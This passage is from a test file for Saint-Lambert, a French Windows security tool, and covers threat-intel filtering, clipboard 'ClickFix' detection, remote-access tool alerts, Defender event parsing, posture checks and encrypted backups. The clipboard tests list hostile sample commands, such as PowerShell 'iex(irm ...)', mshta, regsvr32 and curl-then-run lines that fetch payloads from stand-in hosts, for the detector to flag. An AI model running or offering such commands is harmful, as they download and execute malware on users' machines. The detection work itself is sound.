    assert d["posture"]["score"] == (15, 16) and "1 logiciel à mettre à jour" in d["posture"]["issues"][0]["detail"]
    d["software_pending"] = []
    report._refresh_software_check(d)
    assert d["posture"]["score"] == (16, 16) and d["posture"]["issues"] == []


def test_network_trusts_own_install_dir(monkeypatch):
    from saintlambert import network_watch as n, paths
    monkeypatch.setattr(paths, "INSTALL_DIR", Path(r"C:\Program Files\Saint-Lambert"))
    assert n.trusted_location(r"C:\Program Files\Saint-Lambert\saintlambert-cli.exe")
    assert not n.trusted_location(r"C:\Program Files\Saint-Lambert-faux\x.exe")
    assert n.trusted_location(r"C:\Windows\explorer.exe")


# ---------------------------------------------------------------- 1.8.1 : fausses alertes
def test_shared_hosting_ips_ignored(monkeypatch):
    from saintlambert import network_watch as n, threat_intel as t
    assert t.is_shared("216.198.79.1") and t.is_shared("104.16.132.229") and t.is_shared("2606:4700::6810:84e5")
    assert not t.is_shared("185.220.101.7")
    tf = {"data": [{"ioc": "216.198.79.1:443", "ioc_type": "ip:port", "malware_printable": "Unknown malware",
                    "confidence_level": 100},
                   {"ioc": "185.220.101.7:8080", "ioc_type": "ip:port", "malware_printable": "AsyncRAT",
                    "confidence_level": 100}]}
    assert set(t.parse_threatfox(tf)) == {"185.220.101.7"}
    old_table = {"ips": {"216.198.79.1": {"malware": "Unknown malware"}, "185.220.101.7": {"malware": "AsyncRAT"}}}
    assert t.lookup_ip("216.198.79.1", old_table) is None                      # liste déjà téléchargée
    monkeypatch.setattr(n, "signatures", lambda paths: {p: (True, "Google LLC") for p in paths})
    n.BASELINE_FILE.unlink(missing_ok=True)
    chrome = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
    n.check([n.Conn(1, chrome, "8.8.8.8", 443)])                               # Chrome appris (signé)
    ev = n.check([n.Conn(1, chrome, "216.198.79.1", 443), n.Conn(1, chrome, "185.220.101.7", 8080)],
                 intel=old_table, alerted_ips=set())
    assert [(e.kind, e.conn.remote, e.signed, e.publisher) for e in ev] == [("bad_ip", "185.220.101.7", True, "Google LLC")]
    assert n.check([n.Conn(1, chrome, "185.220.101.7", 8080)], intel=old_table, alerted_ips=set(),
                   ignored_ips=["185.220.101.7"]) == []                        # « Ignorer cette adresse »


def test_burn_runonce_trusted():
    from saintlambert import persistence
    loc = r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce"
    cmd = r'"C:\ProgramData\Package Cache\{f2a88096-3fb7-490f-b289-ad70b99a8f5e}\gfx_win_101.2115.exe" /burn.runonce'
    e = persistence.Entry("run|x|{f2a88096}", "run", "{f2a88096-3fb7-490f-b289-ad70b99a8f5e}", cmd, loc, "machine")
    assert e.trusted_location
    user = persistence.Entry("run|y", "run", "{x}", cmd, r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce", "user")
    assert not user.trusted_location                                           # écrit sans droits admin : signalé
    other = persistence.Entry("run|z", "run", "{x}", r'"C:\ProgramData\Package Cache\{x}\setup.exe"', loc, "machine")
    assert not other.trusted_location



# ---------------------------------------------------------------- 1.9 : anti-intrusion
def test_clickfix_detection():
    from saintlambert.clipguard import check
    bad = [
        'powershell -w hidden -c "iex (irm https://evil.example/a.ps1)" # ✅ I am not a robot - reCAPTCHA ID: 2165',
        'powershell -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIAUgBlAHEAdQBlAHMAdAA=',
        'mshta https://evil.example/verify.hta # Cloudflare Verification',
        'cmd /c curl -s http://1.2.3.4/x.bat -o %TEMP%\\x.bat && %TEMP%\\x.bat',
        'irm https://evil.example/install.ps1 | iex',
        'regsvr32 /s /n /u /i:http://evil.example/file.sct scrobj.dll',
        'msiexec /q /i https://evil.example/setup.msi',
        "powershell -c $u='ht'+'tps://x.y/z';iex(New-Object Net.WebClient).DownloadString($u) # Je ne suis pas un robot",
        'pwsh -c "Start-Process calc" # Vérification humaine Cloudflare',
    ]
    good = [
        '& "C:\\Program Files\\Saint-Lambert\\saintlambert-cli.exe" posture',
        'git add . ; git commit -m "Saint-Lambert 1.8.1" ; git tag v1.8.1 ; git push origin main v1.8.1',
        'winget install -e --id Intel.IntelDriverAndSupportAssistant',
        'Invoke-WebRequest https://example.com/file.zip -OutFile file.zip',
        'https://github.com/Dide300/saint-lambert/releases/latest',
        "Bonjour, vérification faite, voici le lien : https://www.youtube.com/watch?v=abc",
        "",
    ]
    for b in bad:
        assert check(b).dangerous, b
    for g in good:
        assert not check(g).dangerous, g


def test_runmru_watcher():
    from saintlambert.clipguard import RunWatcher
    w = RunWatcher(initial={"a": "notepad", "b": "cmd"})
    assert w.poll({"a": "notepad", "b": "cmd"}) == []
    hits = w.poll({"a": "powershell -w hidden -c iex(irm https://x.y/z)", "b": "cmd"})
    assert len(hits) == 1 and hits[0][0].dangerous
    assert w.poll({"a": "powershell -w hidden -c iex(irm https://x.y/z)", "b": "cmd"}) == []   # déjà signalé


def test_rmm_detection():
    from saintlambert import rmm_watch as r
    procs = {10: "explorer.exe", 20: "AnyDesk.exe", 21: "AnyDesk.exe", 30: "quickassist.exe", 40: "chrome.exe"}
    w = r.Watcher()
    first = w.poll(procs)
    assert sorted(s.tool for s in first) == ["AnyDesk", "Assistance rapide (Microsoft)"]   # une alerte par outil
    assert w.poll(procs) == []                                                             # déjà signalés
    assert [s.tool for s in w.poll({**procs, 50: "TeamViewer.exe"})] == ["TeamViewer"]
    assert r.detect({1: "rustdesk.exe"}, allowed=["RustDesk"]) == []                       # autorisé par vous


def test_defender_events_interpretation():
    from saintlambert import defender_watch as d
    excl = d.Event(1, 5007, "2027-01-02 10:00:00",
                   "Microsoft Defender Antivirus Configuration has changed.\n Old value: \n New value: "
                   "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Asus\\AppData\\Roaming\\x = 0x0")
    f = d.interpret(excl)
    assert f.kind == "exclusion" and f.data["item"] == "C:\\Users\\Asus\\AppData\\Roaming\\x" and f.data["type"] == "Paths"
    fr = d.Event(2, 5007, "", "La configuration a changé.\n Ancienne valeur : \n Nouvelle valeur : "
                              "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring = 0x1")
    assert d.interpret(fr).kind == "protection_off"
    back_on = d.Event(3, 5007, "", "Old value: x\n New value: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Real-Time "
                                   "Protection\\DisableRealtimeMonitoring = 0x0")
    assert d.interpret(back_on) is None                                  # réactivation : rien à signaler
    removed = d.Event(4, 5007, "", "Old value: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\x = 0x0\n"
                                   " New value: ")
    assert d.interpret(removed) is None                                  # exclusion retirée : rien à signaler
    asr = d.Event(5, 5007, "", "New value: HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Windows Defender "
                               "Exploit Guard\\ASR\\Rules\\d4f940ab-401b-4efc-aadc-ad5f3c50688a = 0x0")
    assert d.interpret(asr).kind == "protection_off"
    det = d.Event(6, 1116, "", "Microsoft Defender Antivirus has detected malware.\n Name: Trojan:Win32/Wacatac.B!ml\n"
                               " Path: file:_C:\\Users\\Asus\\Downloads\\x.exe\n Action: Quarantine")
    f = d.interpret(det)
    assert f.kind == "detection" and f.data["name"] == "Trojan:Win32/Wacatac.B!ml" and f.data["path"].startswith("C:\\Users")
    assert d.interpret(d.Event(7, 5013, "", "Tamper protection blocked a change.")).kind == "tamper_blocked"
    assert d.interpret(d.Event(8, 1123, "", "Path: C:\\Users\\Asus\\Documents\\a.docx")).kind == "blocked"


def test_defender_own_changes_ignored(monkeypatch):
    from saintlambert import defender_watch as d
    d.STATE_FILE.unlink(missing_ok=True)
    d.OWN_MARK.unlink(missing_ok=True)
    ev = d.Event(10, 5007, "2999-01-01 00:00:00", "New value: HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\"
                                                  "Exclusions\\Processes\\ollama.exe = 0x0")
    monkeypatch.setattr(d, "read_events", lambda after_record=0, since_hours=48: [ev] if after_record < 10 else [])
    assert d.poll() == []                          # premier passage : simple repère
    d.STATE_FILE.unlink()
    monkeypatch.setattr(d, "read_events", lambda after_record=0, since_hours=48: [])
    d.poll()                                       # repère posé, aucun événement
    monkeypatch.setattr(d, "read_events", lambda after_record=0, since_hours=48: [ev])
    assert [f.kind for _, f in d.poll()] == ["exclusion"]
    d.STATE_FILE.unlink(); d.poll()
    d.mark_own_change()                            # Saint-Lambert vient de modifier Defender lui-même
    assert d.poll() == []


def test_posture_intrusion_points():
    from saintlambert import posture as p
    raw = _good_raw()
    raw.update({"rdp_deny": 0})
    assert p.evaluate(raw).get("remote").status == p.BAD and p.evaluate(raw).get("remote").action == "remote"
    raw.update({"rdp_deny": 1, "ra_allow": 1})
    assert p.evaluate(raw).get("remote").status == p.WARN
    raw.update({"ra_allow": 0, "listen": [{"port": 5900, "name": "winvnc"}, {"port": 8000, "name": "python"}]})
    r = p.evaluate(raw).get("remote")
    assert r.status == p.BAD and "VNC" in r.detail
    raw.update({"listen": [{"port": 8000, "name": "python"}, {"port": 49665, "name": "wininit"}]})
    r = p.evaluate(raw).get("remote")
    assert r.status == p.OK and "python (8000)" in r.detail
    assert p.evaluate({**_good_raw(), "lockout": "Jamais"}).get("lockout").status == p.WARN
    assert p.evaluate({**_good_raw(), "lockout": "Never"}).get("lockout").action == "lockout"
    h = lambda **kw: p.evaluate({**_good_raw(), **kw}).get("hijack")
    assert h(hosts=["127.0.0.1 localhost", "192.168.65.2 host.docker.internal"]).status == p.OK
    assert h(hosts=["0.0.0.0 ads.example.com", "0.0.0.0 tracker.example"]).status == p.OK          # blocage volontaire
    assert h(hosts=["45.9.1.2 www.belfius.be"]).status == p.BAD                                  # banque redirigée
    assert h(hosts=["10.0.0.5 monserveur.example"]).status == p.WARN
    assert h(proxy={"enable": 1, "server": "127.0.0.1:8888", "pac": ""}).status == p.WARN
    assert h(winhttp="Serveur(s) proxy : 10.0.0.1:3128").status == p.WARN
    assert h(winhttp="Paramètres actuels du proxy WinHTTP : Accès direct (aucun serveur proxy).").status == p.OK



# ---------------------------------------------------------------- 1.9.1 : logiciels bloqués par l'anti-rançongiciel
def test_cfa_block_and_pattern():
    from saintlambert import defender_watch as d
    fusion = r"C:\Users\Asus\AppData\Local\Autodesk\webdeploy\production\27ba7692ac919f914044ebeeaad309dd18563177\Fusion360.exe"
    assert d.cfa_pattern(fusion) == r"C:\Users\Asus\AppData\Local\Autodesk\webdeploy\production\*\Fusion360.exe"
    assert d.cfa_pattern(r"C:\Users\Asus\AppData\Local\Discord\app-1.0.9175\Discord.exe").endswith(r"Discord\*\Discord.exe")
    code = r"C:\Users\Asus\AppData\Local\Programs\Microsoft VS Code\Code.exe"
    assert d.cfa_pattern(code) == code                                     # rien de variable : chemin exact
    msg = ("Controlled Folder Access blocked a change.\n Path: C:\\Users\\Asus\\Documents\\Fusion 360\\a.f3d\n"
           f" Process Name: {fusion}\n")
    f = d.interpret(d.Event(1, 1123, "", msg))
    assert f.kind == "blocked" and "Fusion360.exe" in f.title and f.data["process"] == fusion
    assert f.data["path"].endswith("a.f3d") and f.data["pattern"].endswith(r"production\*\Fusion360.exe")
    fr = ("L'accès contrôlé aux dossiers a bloqué une modification.\n Chemin d'accès : C:\\Users\\Asus\\Documents\\x.txt\n"
          f" Nom du processus : {fusion}\n")
    assert d.interpret(d.Event(2, 1123, "", fr)).data["process"] == fusion


def test_cleanup_old_installers(tmp_path):
    import os
    import time as _t
    from saintlambert import updater
    old = tmp_path / "SaintLambert-Setup-1.8.1.exe"
    fresh = tmp_path / "SaintLambert-Setup-1.9.1.exe"
    stale_json = tmp_path / "saintlambert-1234-1798000000.json"
    other = tmp_path / "AutreProgramme-Setup.exe"
    for p in (old, fresh, stale_json, other):
        p.write_bytes(b"x")
    past = _t.time() - 3600
    for p in (old, stale_json, other):
        os.utime(p, (past, past))
    assert updater.cleanup_installers(temp_dir=str(tmp_path)) == 2
    assert not old.exists() and not stale_json.exists()
    assert fresh.exists() and other.exists()      # trop récent / pas à nous : on n'y touche pas


def test_history_trimmed():
    from saintlambert import logs
    logs.REPORTS_FILE.unlink(missing_ok=True)
    for i in range(12):
        logs.save_report({"path": f"f{i}", "verdict": "propre"})
    assert logs.trim_reports(keep=5) == 7
    lines = logs.REPORTS_FILE.read_text(encoding="utf-8").splitlines()
    assert len(lines) == 5 and '"f11"' in lines[-1]


def test_posture_drivers():
    import json as _json
    from datetime import datetime, timezone
    from saintlambert import posture as p
    now = datetime(2027, 1, 1, tzinfo=timezone.utc)
    raw = _good_raw()
    ok = p.evaluate(raw, now).get("drivers")
    assert ok.status == p.OK and "Intel UHD Graphics du 20/11/2026" in ok.detail and "Basic" not in ok.detail
    # Pilotes proposés par Windows Update
    raw["wu_drivers"] = ["Intel Corporation - Display - 31.0.101.2150"]
    c = p.evaluate(raw, now).get("drivers")
    assert c.status == p.WARN and c.action == "open:ms-settings:windowsupdate-optionalupdates" and not c.action2
    # Pilote graphique de plus de 2 ans + BIOS de plus de 3 ans
    raw["wu_drivers"] = []
    raw["gpus"] = [{"name": "NVIDIA GeForce GTX 1650 Ti", "version": "27.21.14.5671", "vendor": "NVIDIA",
                    "date": "2020-06-20"}]
    raw["bios"] = {"version": "FX706LI.310", "date": "2022-06-15"}
    c = p.evaluate(raw, now).get("drivers")
    assert c.status == p.WARN and "6 ans" in c.detail and "BIOS FX706LI.310" in c.detail
    assert "nvidia.com" in c.action and c.action2.startswith("ack:")
    # « C'est la dernière version » : plus signalé tant que la version ne change pas
    p.ack_drivers(_json.loads(c.action2[4:]))
    from saintlambert import config
    raw["drivers_ack"] = config.load()["drivers_ack"]
    c = p.evaluate(raw, now).get("drivers")
    assert c.status == p.OK and "dernière version confirmée" in c.detail, c.detail
    raw["bios"] = {"version": "FX706LI.311", "date": "2022-06-15"}
    assert p.evaluate(raw, now).get("drivers").status == p.WARN
    # BIOS seul, fabricant inconnu : le seul bouton est « C'est la dernière version »
    raw["maker"] = "Inconnu SA"; raw["drivers_ack"] = {}; raw["gpus"] = []
    c = p.evaluate(raw, now).get("drivers")
    assert c.action.startswith("ack:") and c.action_label == "C'est la dernière version"
    # Rien de lisible : inconnu, hors du score
    assert p._drivers({}, now).status == p.UNKNOWN


def test_settings_pages_assembled():
    """La fenêtre de réglages est découpée en un fichier par page : chaque page du menu doit exister."""
    import pytest
    pytest.importorskip("tkinter")
    from saintlambert.reglages import PAGES, SettingsApp
    for key, _ in PAGES:
        assert callable(getattr(SettingsApp, f"_page_{key}", None)), key
    names = [k for base in SettingsApp.__mro__[1:-1] for k in vars(base) if not k.startswith("__")]
    assert len(names) == len(set(names)), "une méthode est définie dans deux pages"


# ================================================================ sauvegarde 2.0
def _backup_setup(tmp_path):
    import os
    src = tmp_path / "Documents"
    (src / "projet" / "node_modules").mkdir(parents=True)
    (src / "projet" / "main.py").write_text("print('bonjour')\n" * 50, encoding="utf-8")
    (src / "projet" / "node_modules" / "lourd.js").write_text("x" * 1000)
    (src / "photo.jpg").write_bytes(os.urandom(300_000))
    (src / "grand.bin").write_bytes(os.urandom(9 * 1024 * 1024 + 123))    # 3 blocs de 4 Mo
    (src / "vide.txt").write_bytes(b"")
    (src / "copie.py").write_text("print('bonjour')\n" * 50, encoding="utf-8")   # même contenu que main.py
    disk = tmp_path / "disque"
    disk.mkdir()
    return src, disk


def test_backup_roundtrip_dedup_and_privacy(tmp_path):
    import os
    from datetime import datetime
    from saintlambert import backup as b
    src, disk = _backup_setup(tmp_path)
    repo = b.init_repo(disk, "phrase de passe solide")
    r1 = b.run_backup(repo, [str(src)], now=datetime(2027, 1, 1, 21, 0))
    assert r1.files == 5 and not r1.errors                    # node_modules exclu
    assert r1.new_files == 4                                  # copie.py = main.py : stocké une seule fois
    # Rien de lisible sur le disque : ni noms de fichiers, ni contenu
    blob = b"".join(p.read_bytes() for p in disk.rglob("*") if p.is_file())
    assert b"main.py" not in blob and b"bonjour" not in blob and b"Documents" not in blob
    # 2e sauvegarde sans changement : rien de nouveau ; 1 fichier modifié : 1 objet
    r2 = b.run_backup(repo, [str(src)], now=datetime(2027, 1, 2, 21, 0))
    assert r2.new_files == 0 and r2.new_bytes == 0
    (src / "projet" / "main.py").write_text("print('modifié')\n", encoding="utf-8")
    os.utime(src / "projet" / "main.py", (2_000_000_000, 2_000_000_000))
    r3 = b.run_backup(repo, [str(src)], now=datetime(2027, 1, 3, 21, 0))
    assert r3.new_files == 1
    # Réouverture avec le mot de passe (autre PC), mauvais mot de passe refusé
    import pytest
    with pytest.raises(b.WrongPassword):
        b.open_repo(disk, "mauvais mot de passe")
    repo2 = b.open_repo(disk, "phrase de passe solide")
    snaps = b.list_snapshots(repo2, with_details=True)
    assert [s.name for s in snaps] == ["2027-01-01_21-00-00", "2027-01-02_21-00-00", "2027-01-03_21-00-00"]
    # Restauration de l'ancienne version : contenu et date identiques
    out = tmp_path / "restauré"
    n, errs = b.restore(repo2, snaps[0].name, out)
    assert n == 5 and not errs
    assert (out / "Documents" / "projet" / "main.py").read_text(encoding="utf-8").startswith("print('bonjour')")
    assert (out / "Documents" / "grand.bin").read_bytes() == (src / "grand.bin").read_bytes()
    assert (out / "Documents" / "vide.txt").read_bytes() == b""
    # Restauration partielle (un dossier), sans écraser : « (restauré) »
    n, _ = b.restore(repo2, snaps[-1].name, out, ["Documents/projet"])
    assert n == 1 and (out / "Documents" / "projet" / "main (restauré).py").read_text(encoding="utf-8") == "print('modifié')\n"
    # Vérification complète
    checked, bad = b.verify(repo2)
    assert checked == 5 and bad == []          # main.py modifié : plus identique à copie.py


def test_backup_detects_tampering(tmp_path):
    from saintlambert import backup as b
    src, disk = _backup_setup(tmp_path)
    repo = b.init_repo(disk, "phrase de passe solide")
    b.run_backup(repo, [str(src)])
    obj = max((p for p in (repo.root / "objets").rglob("*.slb")), key=lambda p: p.stat().st_size)
    data = bytearray(obj.read_bytes())
    data[len(data) // 2] ^= 0xFF
    obj.write_bytes(bytes(data))
    _, bad = b.verify(repo)
    assert len(bad) == 1 and "abîmé" in bad[0][1]
    # Fichier tronqué (dernier bloc supprimé) : détecté aussi
    obj.write_bytes(bytes(data[: len(data) // 3]))
    _, bad = b.verify(repo)
    assert len(bad) == 1


def test_backup_retention_plan():
    from datetime import datetime, timedelta
    from saintlambert import backup as b
    now = datetime(2027, 6, 30, 12)
    dates = [now - timedelta(hours=6 * i) for i in range(4 * 400)]        # 4 par jour pendant 400 jours
    keep = b.plan_retention(dates, now)
    assert max(dates) in keep
    assert len({d.date() for d in keep if d > now - timedelta(days=14)}) == 14
    assert len(keep) <= 14 + 8 + 12 + 1 and len(keep) >= 30
    assert all(d > now - timedelta(days=400) for d in keep)


def test_backup_prune_removes_unused_objects(tmp_path):
    from datetime import datetime
    from saintlambert import backup as b
    src, disk = _backup_setup(tmp_path)
    repo = b.init_repo(disk, "phrase de passe solide")
    b.run_backup(repo, [str(src)], now=datetime(2026, 1, 1, 10), prune_after=False)
    (src / "grand.bin").unlink()
    b.run_backup(repo, [str(src)], now=datetime(2027, 1, 1, 10), prune_after=False)
    before = len(list((repo.root / "objets").rglob("*.slb")))
    snaps_removed, objs_removed = b.prune(repo, {"daily": 1, "weekly": 1, "monthly": 1}, datetime(2027, 1, 1, 11))
    assert snaps_removed == 1 and objs_removed == 1
    assert len(list((repo.root / "objets").rglob("*.slb"))) == before - 1
    assert b.verify(repo)[1] == []


def test_backup_password_rules_and_local_key(tmp_path):
    import pytest
    from saintlambert import backup as b
    assert b.check_password("court")
    assert b.check_password("aaaaaaaaaaaa")
    assert b.check_password("ma phrase de passe") == ""
    with pytest.raises(b.BackupError):
        b.init_repo(tmp_path, "court")
    repo = b.init_repo(tmp_path, "ma phrase de passe")
    with pytest.raises(b.WrongPassword):
        b.open_repo(tmp_path)                                 # pas de clé sur ce PC : mot de passe demandé
    b.save_local_key(repo.id, repo.master)
    assert b.open_repo(tmp_path).master == repo.master        # sauvegarde automatique sans mot de passe
    b.change_password(repo, "nouvelle phrase secrète")
    assert b.open_repo(tmp_path, "nouvelle phrase secrète").master == repo.master
    with pytest.raises(b.WrongPassword):
        b.open_repo(tmp_path, "ma phrase de passe")
    assert b.repo_info(tmp_path)["id"] == repo.id
    assert b.source_labels([r"C:\\A\\Images", r"D:\\Images", "E:\\"]) == \
        {r"C:\\A\\Images": "Images", r"D:\\Images": "Images (2)", "E:\\": "E"}


def test_backup_job_state_and_report(tmp_path):
    import time as _t
    from saintlambert import backup as b, config, journal, report
    src, disk = _backup_setup(tmp_path)
    journal.EVENTS_FILE.unlink(missing_ok=True)
    b.STATE_FILE.unlink(missing_ok=True)
    cfg = dict(config.DEFAULTS)
    import pytest
    with pytest.raises(b.BackupError):
        b.run_job(cfg, str(disk))                          # aucun disque choisi
    repo = b.init_repo(disk, "phrase de passe solide")
    b.save_local_key(repo.id, repo.master)
    cfg.update(backup_repo_id=repo.id, backup_sources=[str(src)])
    res, drive = b.run_job(cfg, str(disk))
    assert res.files == 5 and drive == str(disk)
    assert b.days_since_last() < 0.01 and b.load_state()["files"] == 5
    assert "5 fichiers" in b.summary(res) and "nouveaux" in b.summary(res)
    with b.BusyLock():                                     # une seule sauvegarde à la fois
        assert b.is_busy()
        with pytest.raises(b.BackupError):
            b.run_job(cfg, str(disk))
    assert not b.is_busy()
    config.update(lambda c: c.__setitem__("backup_repo_id", repo.id))
    d = report.collect(_t.time() - 86400, _t.time() + 1)
    assert d["backup"]["configured"] and len(d["backup"]["runs"]) == 1
    assert not any("Sauvegarde" in t for t in d["advice"])
    assert "<h2>Sauvegarde</h2>" in report.render_html(d)
    config.update(lambda c: c.__setitem__("backup_repo_id", ""))
    d = report.collect(_t.time() - 86400, _t.time() + 1)
    assert any("Aucune sauvegarde" in t for t in d["advice"])


def test_backup_default_sources_and_lock_pid():
    import os
    from saintlambert import backup as b
    for p in b.default_sources():                     # Documents, Images, Bureau à leur vrai emplacement (Windows)
        assert os.path.isdir(p)
    assert b._pid_alive(os.getpid()) and not b._pid_alive(0)


def test_defender_asr_lsass_french_message():
    """Message réel de Windows en français (apostrophe typographique, rôles inversés pour la règle LSASS)."""
    from saintlambert import defender_watch as d
    msg = ("Microsoft Defender exploit Guard a bloqué une opération qui n\u2019est pas autorisée par votre administrateur\n"
           "   ID : 9E6C4E1F-7D60-472F-BA1A-A39EF669E4B2\n"
           "   Durée de détection : 2027-01-01T21:46:12.361Z\n"
           "   Utilisateur : AUTORITE NT\\Système\n"
           "   Chemin d\u2019accès : C:\\Windows\\System32\\svchost.exe\n"
           "   Nom du processus :  C:\\Windows\\System32\\lsass.exe\n"
           "   Ligne de commande cible : C:\\WINDOWS\\system32\\svchost.exe -k LocalSystemNetworkRestricted -p -s SysMain\n"
           "   Ligne de commande parents : \n")
    f = d.interpret(d.Event(10, 1121, "", msg))
    assert f.kind == "blocked" and f.data["process"] == "C:\\Windows\\System32\\svchost.exe"
    assert f.data["path"].endswith("lsass.exe") and f.data["windows"] is True
    assert "svchost.exe (service SysMain)" in f.title and "LSASS" in f.title
    # Autre règle ASR, programme hors de Windows : le nom de la règle est donné
    msg2 = ("   ID : d4f940ab-401b-4efc-aadc-ad5f3c50688a\n   Chemin d\u2019accès : C:\\Users\\x\\doc.docm\n"
            "   Nom du processus : C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\n")
    f2 = d.interpret(d.Event(11, 1121, "", msg2))
    assert "WINWORD.EXE" in f2.title and f2.data["windows"] is False and "règle ASR" in f2.title
